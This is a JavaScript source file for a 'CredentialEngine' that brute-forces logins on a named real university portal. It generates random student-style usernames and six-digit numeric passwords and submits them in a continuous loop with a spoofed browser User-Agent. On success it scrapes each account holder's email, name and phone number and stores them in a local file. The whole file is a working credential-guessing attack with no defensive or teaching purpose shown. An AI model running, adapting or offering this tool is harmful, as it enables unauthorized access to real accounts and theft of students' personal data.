const axios = require('axios');
const fs = require('fs');
const path = require('path');
const Database = require('./database');

class CredentialEngine {
    constructor() {
        this.LOGIN_URL = 'https://unidel.waeup.org/login';
        this._isRunning = false;
        this.intervalId = null;
        this.usersFile = path.join(__dirname, '..', 'data', 'users.json');
        this.logsFile = path.join(__dirname, '..', 'logs', `attempts_${new Date().toISOString().split('T')[0]}.log`);
        this.db = new Database();
        
        // Stats
        this.stats = {
            total_generated: 0,
            successful_logins: 0,
            failed_logins: 0,
            started_at: null
        };
        
        // Data storage
        this.users = this.loadUsers();
        this.logs = [];
        
        // Ensure directories exist
        const dirs = [path.dirname(this.usersFile), path.dirname(this.logsFile)];
        dirs.forEach(dir => {
            if (!fs.existsSync(dir)) {
                fs.mkdirSync(dir, { recursive: true });
            }
        });
        
        // Create axios instance with config
        this.axiosClient = axios.create({
            timeout: 30000,
            maxRedirects: 5,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
        });
    }

    generateUsername() {
        return 'D102' + Math.floor(1000 + Math.random() * 9000);
    }

    generatePassword() {
        return String(Math.floor(100000 + Math.random() * 900000));
    }

    generateCredential() {
        return {
            username: this.generateUsername(),
            password: this.generatePassword()
        };
    }

    loadUsers() {
        try {
            if (fs.existsSync(this.usersFile)) {
                const data = fs.readFileSync(this.usersFile, 'utf8');
                return JSON.parse(data);
            }
        } catch (e) {
            console.error('Error loading users:', e.message);
        }
        return [];
    }

    saveUsers() {
        try {
            fs.writeFileSync(this.usersFile, JSON.stringify(this.users, null, 2));
        } catch (e) {
            console.error('Error saving users:', e.message);
        }
    }

    logAttempt(credential, success, userInfo = null, error = null) {
        const logEntry = {
            timestamp: new Date().toISOString(),
            username: credential.username,
            password: credential.password,
            success,
            user_info: userInfo,
            error
        };
        
        this.logs.push(logEntry);
        
        try {
            fs.appendFileSync(this.logsFile, JSON.stringify(logEntry) + '\n');
        } catch (e) {
            console.error('Error writing log:', e.message);
        }
    }

    async attemptLogin(username, password) {
        const url = `${this.LOGIN_URL}?login=${username}&password=${password}`;
        
        try {
            const response = await this.axiosClient.get(url);
            
            // Try to extract user information
            const userInfo = this.extractUserInfo(response.data, username);
            return userInfo;
        } catch (error) {
            throw new Error(`Login request failed: ${error.message}`);
        }
    }

    extractUserInfo(html, username) {
        const emailMatch = html.match(/["']?email["']?\s*:\s*["']([^"']+)["']/i);
        const nameMatch = html.match(/["']?name["']?\s*:\s*["']([^"']+)["']/i);
        const phoneMatch = html.match(/["']?phone["']?\s*:\s*["']([^"']+)["']/i);
        
        const userInfo = {
            username,
            email: emailMatch ? emailMatch[1] : `${username}@example.com`,
            full_name: nameMatch ? nameMatch[1] : `User ${username}`,
            phone_number: phoneMatch ? phoneMatch[1] : '',
            logged_in_at: new Date().toISOString()
        };
        
        return (emailMatch || nameMatch || phoneMatch) ? userInfo : null;
    }

    async processCredential(credential) {
        this.stats.total_generated++;
        
        const result = {
            credential,
            success: false,
            timestamp: new Date().toISOString()
        };
        
        try {
            const userInfo = await this.attemptLogin(credential.username, credential.password);
            
            if (userInfo) {
                this.stats.successful_logins++;
                this.users.push(userInfo);
                this.saveUsers();
                result.success = true;
                result.user_info = userInfo;
                this.logAttempt(credential, true, userInfo);
            } else {
                this.stats.failed_logins++;
                this.db.addFailed(credential.username, credential.password, 'Login failed');
                result.error = 'Login failed';
                this.logAttempt(credential, false, null, 'Login failed');
            }
        } catch (error) {
            this.stats.failed_logins++;
            this.db.addFailed(credential.username, credential.password, error.message);
            result.error = error.message;
            this.logAttempt(credential, false, null, error.message);
        }
        
        return result;
    }

    async runOnce() {
        const credential = this.generateCredential();
        
        if (this.db.isFailed(credential.username)) {
            return this.runOnce();
        }
        
        return this.processCredential(credential);
    }

    start(delay = 1000) {
        if (this._isRunning) return;
        
        this._isRunning = true;
        this.stats.started_at = new Date().toISOString();
        
        console.log(`🚀 Engine started at ${new Date().toISOString()}`);
        console.log(`🎯 Login URL: ${this.LOGIN_URL}`);
        
        const runLoop = async () => {
            const result = await this.runOnce();
            
            const status = result.success ? '✓ SUCCESS' : '✗ FAILED';
            const timestamp = result.timestamp.split('T')[1].split('.')[0];
            
            if (result.success) {
                console.log(`[${timestamp}] ${status} - ${result.credential.username} -> ${result.user_info?.email || 'N/A'}`);
            } else {
                console.log(`[${timestamp}] ${status} - ${result.credential.username}`);
            }
        };
        
        runLoop();
        this.intervalId = setInterval(runLoop, delay);
    }

    stop() {
        if (!this._isRunning) return;
        
        this._isRunning = false;
        if (this.intervalId) {
            clearInterval(this.intervalId);
            this.intervalId = null;
        }
        
        console.log(`\n🛑 Engine stopped at ${new Date().toISOString()}`);
        this.printStats();
    }

    isRunning() {
        return this._isRunning;
    }

    getStats() {
        return { ...this.stats };
    }

    getUsers() {
        return [...this.users];
    }

    getLogs() {
        return [...this.logs];
    }

    printStats() {
        const dbStats = this.db.getStats();
        console.log('\n' + '='.repeat(50));
        console.log('CREDENTIAL ENGINE STATISTICS');
        console.log('='.repeat(50));
        console.log(`Total Generated:    ${this.stats.total_generated}`);
        console.log(`Successful Logins:  ${this.stats.successful_logins}`);
        console.log(`Failed Logins:      ${this.stats.failed_logins}`);
        console.log(`Total in DB:        ${dbStats.total_failed}`);
        console.log(`Users Saved:        ${this.users.length}`);
        console.log('='.repeat(50));
    }

    cleanup() {
        this.stop();
        this.db.close();
    }
}

module.exports = CredentialEngine;
